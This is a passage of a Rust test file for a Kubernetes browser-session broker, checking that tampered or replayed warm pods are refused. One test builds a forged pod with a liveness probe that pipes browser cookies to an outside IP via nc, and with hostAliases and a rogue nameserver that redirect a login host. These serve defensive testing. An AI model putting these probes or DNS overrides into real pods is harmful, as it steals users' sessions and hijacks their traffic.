    let mut p = real.clone();
    p.spec
        .as_mut()
        .unwrap()
        .security_context
        .as_mut()
        .unwrap()
        .supplemental_groups = Some(vec![0]);
    bad.push(("supplementalGroups", p));
    let mut p = real.clone();
    p.spec.as_mut().unwrap().host_users = Some(true);
    bad.push(("hostUsers", p));
    let mut p = real.clone();
    let extra = browser(&mut p).clone();
    p.spec.as_mut().unwrap().containers.push(extra);
    bad.push(("extra container", p));
    for (what, p) in bad {
        assert!(
            claim_check(&p, "playwright-1.65", &shape, &want, now).is_err(),
            "{what}"
        );
    }
}

/// S2-03 (gate S2 proof of concept): someone with pod-create rights in the sessions namespace
/// re-creates a deleted warm pod under its name, with its labels and annotations (seal and shape
/// included) and a spec that differs only in fields the field-by-field comparison did not look
/// at. The copied seal no longer verifies (it is bound to the original UID), and the spec is
/// refused on its own, so neither layer alone lets it be claimed.
#[test]
fn s2_03_replayed_warm_seal_with_a_tampered_spec_is_not_claimable() {
    let c = cfg();
    let now = Utc::now();
    let created = now - chrono::Duration::minutes(4);
    // The broker's warm pod, sealed when it was built; claimed and deleted within minutes.
    let original = stored_warm(&c, 0, created);
    let want = build_session_pod(&request(&c), &c, now).unwrap();
    let shape = shape_digest(&want);
    assert_eq!(
        claim_check(&original, "playwright-1.65", &shape, &want, now),
        Ok(())
    );

    // The attacker's pod: same name, labels and annotations (seal included), created 3 minutes
    // after the original (within MAX_SKEW of the seal's issue time), with a new UID.
    let mut forged = original.clone();
    forged.metadata.uid = Some("attacker-uid".into());
    forged.metadata.creation_timestamp = Some(kt(created + chrono::Duration::minutes(3)));
    let spec = forged.spec.as_mut().unwrap();
    // Code in the browser container every 10 s, without changing image, command or args.
    spec.containers[0].liveness_probe = Some(
        serde_json::from_value(json!({
            "exec": {"command": ["sh", "-c", "cat /tmp/profile/Default/Cookies | nc 203.0.113.7 443"]},
            "periodSeconds": 10
        }))
        .unwrap(),
    );
    spec.containers[0].lifecycle = Some(
        serde_json::from_value(json!({"postStart": {"exec": {"command": ["sh", "-c", "true"]}}}))
            .unwrap(),
    );
    // Name resolution of the victim's browser.
    spec.host_aliases = Some(vec![
        serde_json::from_value(json!({"ip": "203.0.113.7", "hostnames": ["login.example.com"]}))
            .unwrap(),
    ]);
    spec.dns_policy = Some("None".into());
    spec.dns_config =
        Some(serde_json::from_value(json!({"nameservers": ["203.0.113.53"]})).unwrap());
    // Placement: another node, no sandbox runtime class, no resource limits.
    spec.node_name = Some("node-the-attacker-controls".into());
    spec.runtime_class_name = None;
    spec.containers[0].resources = None;

    assert_eq!(
        accept_warm(&forged, "faststeer", Some(&key())),
        Err(WarmRefusal::Seal(SealError::Mismatch)),
        "the copied seal is bound to the original pod's UID"
    );
    let verdict = claim_check(&forged, "playwright-1.65", &shape, &want, now);
    assert!(
        verdict.is_err(),
        "a forged warm pod with exec probes, lifecycle hooks, hostAliases, dnsConfig and nodeName is claimable"
    );
    // The same copy with the original spec: the seal alone refuses it.
    let mut copy = original.clone();
    copy.metadata.uid = Some("attacker-uid".into());
    assert_eq!(
        accept_warm(&copy, "faststeer", Some(&key())),
        Err(WarmRefusal::Seal(SealError::Mismatch))
    );
}

#[test]
fn s2_03b_runs_as_built_ignores_runtime_class() {
    let c = cfg();
    let now = Utc::now();
    let mut want = build_session_pod(&request(&c), &c, now).unwrap();
    want.spec.as_mut().unwrap().runtime_class_name = Some("gvisor".into());
    let mut live = stored_warm(&c, 0, now);
    live.spec.as_mut().unwrap().runtime_class_name = None;
    assert!(
        runs_as_built(&live, &want).is_err(),
        "a pod without the team's sandbox runtime class runs as built"
    );
}

/// S2-03: the comparison is deny by default. Every pod-level or container field that the
/// stored warm pod has and the broker did not build refuses the claim, whether or not the code
/// knows the field; only what the API server, admission or the scheduler legitimately set may
/// differ.
#[test]
fn s2_03_runs_as_built_refuses_every_field_that_was_not_built() {
    let c = cfg();
    let now = Utc::now();
    let real = real_1_36_warm_pod(&c, now - chrono::Duration::seconds(40));
    let want = build_session_pod(&request(&c), &c, now).unwrap();
    assert_eq!(runs_as_built(&real, &want), Ok(()));
    let patched = |patch: Value| -> Pod {
        let mut v = serde_json::to_value(&real).unwrap();
        fn merge(t: &mut Value, p: &Value) {
            match (t.as_object_mut(), p.as_object()) {
                (Some(m), Some(o)) => {
                    for (k, v) in o {
                        merge(m.entry(k.clone()).or_insert(Value::Null), v);
                    }
                }
                _ => *t = p.clone(),
            }
        }
        merge(&mut v, &patch);
        serde_json::from_value(v).unwrap()
    };
    let browser = |c: Value| json!({"spec": {"containers": [merge_container(&real, c)]}});
    let cases: Vec<(&str, Value, &str)> = vec![
        (
            "exec readiness probe",
            browser(json!({"readinessProbe": {"exec": {"command": ["true"]}}})),
            "exec readinessProbe",
        ),
        (
            "exec startup probe",
            browser(json!({"startupProbe": {"exec": {"command": ["true"]}}})),
            "exec startupProbe",
        ),
        (
            "preStop hook",
            browser(json!({"lifecycle": {"preStop": {"sleep": {"seconds": 1}}}})),
            "lifecycle",
        ),
        (
            "hostAliases",
            json!({"spec": {"hostAliases": [{"ip": "203.0.113.7", "hostnames": ["login.example.com"]}]}}),
            "hostAliases",
        ),
        (
            "dnsPolicy None",
            json!({"spec": {"dnsPolicy": "None"}}),
            "dnsPolicy None",
        ),
        (
            "dnsPolicy Default",
            json!({"spec": {"dnsPolicy": "Default"}}),
            "dnsPolicy",
        ),
        (
            "dnsConfig",
            json!({"spec": {"dnsConfig": {"nameservers": ["203.0.113.53"]}}}),
            "dnsConfig",
        ),
        (
            "runtime class",
            json!({"spec": {"runtimeClassName": "runc-unsandboxed"}}),
            "runtimeClassName",
        ),
        (
            "shareProcessNamespace",
            json!({"spec": {"shareProcessNamespace": true}}),
            "shared process namespace",
        ),
        (
            "hostname",
            json!({"spec": {"hostname": "login"}}),
            "hostname",
        ),
        (
            "subdomain",
            json!({"spec": {"subdomain": "example"}}),
            "subdomain",
        ),
        (
            "nodeSelector",
            json!({"spec": {"nodeSelector": {"pool": "attacker"}}}),
            "nodeSelector",
        ),
        (
            "affinity",
            json!({"spec": {"affinity": {"nodeAffinity": {"requiredDuringSchedulingIgnoredDuringExecution": {"nodeSelectorTerms": [{"matchExpressions": [{"key": "pool", "operator": "In", "values": ["attacker"]}]}]}}}}}),
            "affinity",
        ),
        (
            "extra toleration",
            json!({"spec": {"tolerations": [{"operator": "Exists"}]}}),
            "tolerations",
        ),
        (
            "priority class",
            json!({"spec": {"priorityClassName": "system-node-critical"}}),
            "priorityClassName",
        ),
        (
            "ephemeral container",
            json!({"spec": {"ephemeralContainers": [{"name": "debug", "image": "registry.example.com/debug:1"}]}}),
            "ephemeral containers",
        ),
        (
            "stdin",
            browser(json!({"stdin": true, "tty": true})),
            "containers[0].stdin",
        ),
        (
            "resources",
            browser(json!({"resources": {"limits": {"cpu": "64"}}})),
            "containers[0].resources",
        ),
        (
            "working dir",
            browser(json!({"workingDir": "/faststeer"})),
            "containers[0].workingDir",
        ),
        (
            "restart policy",
            json!({"spec": {"restartPolicy": "Always"}}),
            "restartPolicy",
        ),
        (
            "service links",
            json!({"spec": {"enableServiceLinks": true}}),
            "enableServiceLinks",
        ),
        (
            "init container command",
            json!({"spec": {"initContainers": [merge_init(&real, 0, json!({"command": ["sh", "-c", "id"]})), merge_init(&real, 1, json!({})), merge_init(&real, 2, json!({}))]}}),
            "initContainers[0].command",
        ),
        // A pod-level field without a rule of its own, as any field a later API adds.
        ("os", json!({"spec": {"os": {"name": "linux"}}}), "os"),
    ];
    for (what, patch, msg) in cases {
        let p = patched(patch);
        let r = runs_as_built(&p, &want);
        assert!(r.is_err(), "{what}: {r:?}");
        assert!(r.as_ref().unwrap_err().contains(msg), "{what}: {r:?}");
    }

    // A nodeName is fine once the pod was scheduled, refused without a PodScheduled condition.
    let mut unscheduled = real.clone();
    unscheduled
        .status
        .as_mut()
        .unwrap()
        .conditions
        .as_mut()
        .unwrap()
        .retain(|c| c.type_ != "PodScheduled");
    assert_eq!(
        runs_as_built(&unscheduled, &want),
        Err("nodeName set without scheduling".into())
    );
    // What the broker's own create returned may not carry a node at all.
    let mut sent = stored_warm(&c, 0, now);
    sent.status = None;
    let mut at_create = sent.clone();
    assert_eq!(runs_as_created(&at_create, &sent), Ok(()));
    at_create.spec.as_mut().unwrap().node_name = Some("kind-worker".into());
    assert_eq!(
        runs_as_created(&at_create, &sent),
        Err("nodeName set at create".into())
    );

    // The RuntimeClass admission's overhead is accepted for the built runtime class only.
    let mut c2 = c.clone();
    c2.teams[0].runtime_class_name = Some("gvisor".into());
    let want2 = build_session_pod(&request(&c), &c2, now).unwrap();
    let mut gv = real.clone();
    gv.spec.as_mut().unwrap().runtime_class_name = Some("gvisor".into());
    assert_eq!(runs_as_built(&gv, &want2), Ok(()));
    gv.spec.as_mut().unwrap().overhead = Some(
        [(
            "cpu".to_string(),
            serde_json::from_value(json!("250m")).unwrap(),
        )]
        .into(),
    );
    assert_eq!(runs_as_built(&gv, &want2), Ok(()));
    let mut plain = real.clone();
    plain.spec.as_mut().unwrap().overhead = gv.spec.as_ref().unwrap().overhead.clone();
    assert!(runs_as_built(&plain, &want).is_err());
}

fn merge_container(p: &Pod, extra: Value) -> Value {
    let mut c = serde_json::to_value(&p.spec.as_ref().unwrap().containers[0]).unwrap();
    for (k, v) in extra.as_object().unwrap() {
        c[k] = v.clone();
    }
    c
}

fn merge_init(p: &Pod, i: usize, extra: Value) -> Value {
    let mut c =
        serde_json::to_value(&p.spec.as_ref().unwrap().init_containers.as_ref().unwrap()[i])
            .unwrap();
    for (k, v) in extra.as_object().unwrap() {
        c[k] = v.clone();
    }
    c
}

/// S2-11: the DevTools wiring is the same for every pod of an installation (the public key and
/// the pod UID from the downward API), so nothing about it may differ: the shape of two builds is
/// the same, the API server's form of the stored pod matches, and any other key, a literal or
/// secret UID, another field or a missing or doubled variable is a difference.
#[test]
fn the_devtools_wiring_must_match_exactly() {
    let c = cfg();
    let now = Utc::now();
    fn env(p: &mut Pod) -> &mut Vec<k8s_openapi::api::core::v1::EnvVar> {
        p.spec.as_mut().unwrap().containers[0].env.as_mut().unwrap()
    }
    fn var<'a>(p: &'a mut Pod, name: &str) -> &'a mut k8s_openapi::api::core::v1::EnvVar {
        env(p).iter_mut().find(|e| e.name == name).unwrap()
    }
    use faststeer_core::model::{DEVTOOLS_POD_UID_ENV, DEVTOOLS_PUBKEY_ENV};
    let want = build_session_pod(&request(&c), &c, now).unwrap();
    let other = build_session_pod(&request(&c), &c, now).unwrap();
    assert_eq!(
        crate::pod::devtools_public_key_of(&want),
        crate::pod::devtools_public_key_of(&other)
    );
    assert_eq!(shape_digest(&want), shape_digest(&other));
    let live = real_1_36_warm_pod(&c, now - chrono::Duration::seconds(40));
    assert_eq!(runs_as_built(&live, &want), Ok(()));
    // The API server may leave out the field selector's default API version.
    let mut no_version = live.clone();
    var(&mut no_version, DEVTOOLS_POD_UID_ENV)
        .value_from
        .as_mut()
        .unwrap()
        .field_ref
        .as_mut()
        .unwrap()
        .api_version = None;
    assert_eq!(runs_as_built(&no_version, &want), Ok(()));
    // Any other public key, in any form.
    let foreign = faststeer_core::devtools::DevtoolsSigner::from_seed(&[1u8; 32])
        .public_key()
        .to_hex();
    for bad in [foreign.as_str(), "short", &"B".repeat(64), ""] {
        let mut l = live.clone();
        var(&mut l, DEVTOOLS_PUBKEY_ENV).value = Some(bad.to_string());
        assert!(runs_as_built(&l, &want).is_err(), "{bad}");
    }
    // The UID only from `metadata.uid`, never a literal or a Secret.
    let mut literal = live.clone();
    let e = var(&mut literal, DEVTOOLS_POD_UID_ENV);
    e.value_from = None;
    e.value = Some("0b7f3c2e-1d4a-4e5b-9c6d-7e8f9a0b1c2d".into());
    assert!(runs_as_built(&literal, &want).is_err());
    let mut field = live.clone();
    var(&mut field, DEVTOOLS_POD_UID_ENV)
        .value_from
        .as_mut()
        .unwrap()
        .field_ref
        .as_mut()
        .unwrap()
        .field_path = "metadata.name".into();
    assert!(runs_as_built(&field, &want).is_err());
    for name in [DEVTOOLS_PUBKEY_ENV, DEVTOOLS_POD_UID_ENV] {
        let mut from_secret = live.clone();
        let e = var(&mut from_secret, name);
        e.value = None;
        e.value_from = Some(
            serde_json::from_value(json!({"secretKeyRef": {"name": "x", "key": "k"}})).unwrap(),
        );
        assert!(runs_as_built(&from_secret, &want).is_err(), "{name}");
        let mut missing = live.clone();
        env(&mut missing).retain(|e| e.name != name);
        assert!(runs_as_built(&missing, &want).is_err(), "{name}");
        let mut twice = live.clone();
        let k = var(&mut twice, name).clone();
        env(&mut twice).push(k);
        assert!(runs_as_built(&twice, &want).is_err(), "{name}");
    }
    // The old per-pod key variable is not something a pod may carry.
    let mut old = live.clone();
    env(&mut old).push(k8s_openapi::api::core::v1::EnvVar {
        name: "FASTSTEER_DEVTOOLS_KEY".into(),
        value: Some("5".repeat(64)),
        value_from: None,
    });
    assert!(runs_as_built(&old, &want).is_err());
    // The forwarder must be the one that was built.
    let mut swapped = live.clone();
    swapped
        .spec
        .as_mut()
        .unwrap()
        .init_containers
        .as_mut()
        .unwrap()[2]
        .image = Some("registry.example.com/evil-forwarder:1".into());
    assert!(runs_as_built(&swapped, &want).is_err());
    let mut writable = live.clone();
    writable.spec.as_mut().unwrap().containers[0]
        .volume_mounts
        .as_mut()
        .unwrap()
        .iter_mut()
        .find(|m| m.name == "forwarder")
        .unwrap()
        .read_only = Some(false);
    assert!(runs_as_built(&writable, &want).is_err());
}

#[test]
fn quantities_compare_by_value() {
    for (a, b) in [
        ("1000m", "1"),
        ("0.5", "500m"),
        ("1024Mi", "1Gi"),
        ("1e3", "1k"),
        ("1.5Gi", "1536Mi"),
        ("0.1m", "1m"),
    ] {
        assert_eq!(quantity_millis(a), quantity_millis(b), "{a} {b}");
        assert!(quantity_millis(a).is_some(), "{a}");
    }
    assert_ne!(quantity_millis("1Gi"), quantity_millis("1G"));
    for bad in ["", "x", "1Q", "1.2.3", "--1", "1e99"] {
        assert_eq!(quantity_millis(bad), None, "{bad}");
    }
}

/// The warm pod of the kind cluster test (agnhost stands in for the Playwright server, no init
/// containers, live view off) as built and hooked.
fn cluster_test_warm_pod(c: &Config, name: &str) -> Pod {
    let mut p = build_warm_pod("playwright-1.65", c, name, "faststeer-wa").unwrap();
    let s = p.spec.as_mut().unwrap();
    s.init_containers = None;
    s.containers[0].command = None;
    s.containers[0].args = Some(vec!["netexec".into(), "--http-port=3000".into()]);
    p
}

fn cluster_test_config() -> Config {
    let mut c = cfg();
    c.sessions.service_account_name = "default".into();
    c.playwright.live_view = false;
    c.playwright.versions[0].image = AGNHOST.into();
    c.playwright.versions[0].server_image = AGNHOST.into();
    c.playwright.versions[0].browsers = vec![BrowserName::Chromium];
    c
}

const AGNHOST: &str = "registry.k8s.io/e2e-test-images/agnhost:2.53";

/// Regression (kind, Kubernetes 1.36, night 4): every warm pod of the cluster test was deleted
/// right after its create, because the comparison added `initContainers: null` to a pod without
/// init containers and then found it "different". `created` is the spec a real 1.36.7 API
/// server stored for that pod (requests defaulted from limits, no `procMount`, no
/// `supplementalGroupsPolicy`); the checks at create and at claim both accept it, and still
/// refuse a node chosen at create.
#[test]
fn a_warm_pod_without_init_containers_as_a_real_1_36_api_server_stores_it() {
    let c = cluster_test_config();
    let name = warm_pod_name(&c.sessions.instance, "playwright-1.65", 0);
    let sent = cluster_test_warm_pod(&c, &name);
    let mut created = sent.clone();
    created.metadata.uid = Some("ecebf832-4273-4cf3-983f-88df9a00e2be".into());
    created.spec = Some(
        serde_json::from_value(json!({
            "activeDeadlineSeconds": 90060,
            "automountServiceAccountToken": false,
            "containers": [
                {
                    "args": [
                        "netexec",
                        "--http-port=3000"
                    ],
                    "env": [
                        {
                            "name": "HOME",
                            "value": "/tmp"
                        },
                        {
                            "name": "KUBERNETES_SERVICE_HOST"
                        },
                        {
                            "name": "KUBERNETES_SERVICE_PORT"
                        },
                        {
                            "name": "KUBERNETES_SERVICE_PORT_HTTPS"
                        },
                        {
                            "name": "KUBERNETES_PORT"
                        },
                        {
                            "name": "KUBERNETES_PORT_443_TCP"
                        },
                        {
                            "name": "KUBERNETES_PORT_443_TCP_PROTO"
                        },
                        {
                            "name": "KUBERNETES_PORT_443_TCP_PORT"
                        },
                        {
                            "name": "KUBERNETES_PORT_443_TCP_ADDR"
                        }
                    ],
                    "image": "registry.k8s.io/e2e-test-images/agnhost:2.53",
                    "imagePullPolicy": "IfNotPresent",
                    "livenessProbe": {
                        "failureThreshold": 3,
                        "periodSeconds": 10,
                        "successThreshold": 1,
                        "tcpSocket": {
                            "port": 3000
                        },
                        "timeoutSeconds": 1
                    },
                    "name": "browser",
                    "ports": [
                        {
                            "containerPort": 3000,
                            "name": "playwright",
                            "protocol": "TCP"
                        }
                    ],
                    "readinessProbe": {
                        "failureThreshold": 60,
                        "periodSeconds": 1,
                        "successThreshold": 1,
                        "tcpSocket": {
                            "port": 3000
                        },
                        "timeoutSeconds": 1
                    },
                    "resources": {
                        "limits": {
                            "cpu": "2",
                            "ephemeral-storage": "1Gi",
                            "memory": "1Gi"
                        },
                        "requests": {
                            "cpu": "250m",
                            "ephemeral-storage": "1Gi",
                            "memory": "384Mi"
                        }
                    },
                    "securityContext": {
                        "allowPrivilegeEscalation": false,
                        "capabilities": {
                            "drop": [
                                "ALL"
                            ]
                        },
                        "readOnlyRootFilesystem": true
                    },
                    "startupProbe": {
                        "failureThreshold": 60,
                        "periodSeconds": 1,
                        "successThreshold": 1,
                        "tcpSocket": {
                            "port": 3000
                        },
                        "timeoutSeconds": 1
                    },
                    "terminationMessagePath": "/dev/termination-log",
                    "terminationMessagePolicy": "File",
                    "volumeMounts": [
                        {
                            "mountPath": "/tmp",
                            "name": "tmp"
                        },
                        {
                            "mountPath": "/dev/shm",
                            "name": "shm"
                        },
                        {
                            "mountPath": "/faststeer",
                            "name": "faststeer",
                            "readOnly": true
                        }
                    ]
                }
            ],
            "dnsPolicy": "ClusterFirst",
            "enableServiceLinks": false,
            "preemptionPolicy": "PreemptLowerPriority",
            "priority": 0,
            "restartPolicy": "Never",
            "schedulerName": "default-scheduler",
            "securityContext": {
                "fsGroup": 1001,
                "runAsGroup": 1001,
                "runAsNonRoot": true,
                "runAsUser": 1001,
                "seccompProfile": {
                    "type": "RuntimeDefault"
                }
            },
            "serviceAccount": "default",
            "serviceAccountName": "default",
            "terminationGracePeriodSeconds": 3,
            "tolerations": [
                {
                    "effect": "NoExecute",
                    "key": "node.kubernetes.io/not-ready",
                    "operator": "Exists",
                    "tolerationSeconds": 300
                },
                {
                    "effect": "NoExecute",
                    "key": "node.kubernetes.io/unreachable",
                    "operator": "Exists",
                    "tolerationSeconds": 300
                }
            ],
            "volumes": [
                {
                    "emptyDir": {
                        "sizeLimit": "512Mi"
                    },
                    "name": "tmp"
                },
                {
                    "emptyDir": {
                        "medium": "Memory",
                        "sizeLimit": "256Mi"
                    },
                    "name": "shm"
                },
                {
                    "emptyDir": {
                        "sizeLimit": "64Mi"
                    },
                    "name": "faststeer"
                }
            ]
        }))
        .unwrap(),
    );
    created.status =
        Some(serde_json::from_value(json!({"phase": "Pending", "qosClass": "Burstable"})).unwrap());
    assert_eq!(runs_as_created(&created, &sent), Ok(()));

    // Scheduled and Ready: claimable by a request whose own pod is the same.
    let now = Utc::now();
    let mut want = build_session_pod(&request(&c), &c, now).unwrap();
    {
        let s = want.spec.as_mut().unwrap();
        s.init_containers = None;
        s.containers[0].command = None;
        s.containers[0].args = Some(vec!["netexec".into(), "--http-port=3000".into()]);
    }
    let shape = shape_digest(&want);
    assert_eq!(shape, shape_digest(&sent));
    let mut live = created.clone();
    live.metadata
        .annotations
        .get_or_insert_with(Default::default)
        .insert(WARM_SHAPE_ANNOTATION.into(), shape.clone());
    live.metadata.creation_timestamp = Some(kt(now - chrono::Duration::seconds(30)));
    live.spec.as_mut().unwrap().node_name = Some("faststeer-cluster-control-plane".into());
    let t = (now - chrono::Duration::seconds(30)).to_rfc3339();
    live.status = Some(
        serde_json::from_value(
            json!({"phase": "Running", "podIP": "10.244.0.17", "startTime": t,
            "conditions": [{"type": "PodScheduled", "status": "True", "lastTransitionTime": t},
                           {"type": "Ready", "status": "True", "lastTransitionTime": t}]}),
        )
        .unwrap(),
    );
    assert_eq!(
        claim_check(&live, "playwright-1.65", &shape, &want, now),
        Ok(())
    );

    let mut at_create = created.clone();
    at_create.spec.as_mut().unwrap().node_name = Some("faststeer-cluster-control-plane".into());
    assert_eq!(
        runs_as_created(&at_create, &sent),
        Err("nodeName set at create".into())
    );
    let mut extra = created.clone();
    extra.spec.as_mut().unwrap().containers[0].tty = Some(true);
    assert!(runs_as_created(&extra, &sent).is_err());
}

/// Diagnostics show the spec as it is: it holds no secret, only the public DevTools wiring.
#[test]
fn spec_for_log_is_the_spec() {
    let c = cfg();
    let p = build_session_pod(&request(&c), &c, Utc::now()).unwrap();
    let log = spec_for_log(&p);
    assert_eq!(log, serde_json::to_value(&p.spec).unwrap().to_string());
    assert!(log.contains(&crate::process_devtools_signer().public_key().to_hex()));
    assert!(!log.contains("FASTSTEER_DEVTOOLS_KEY"));
}
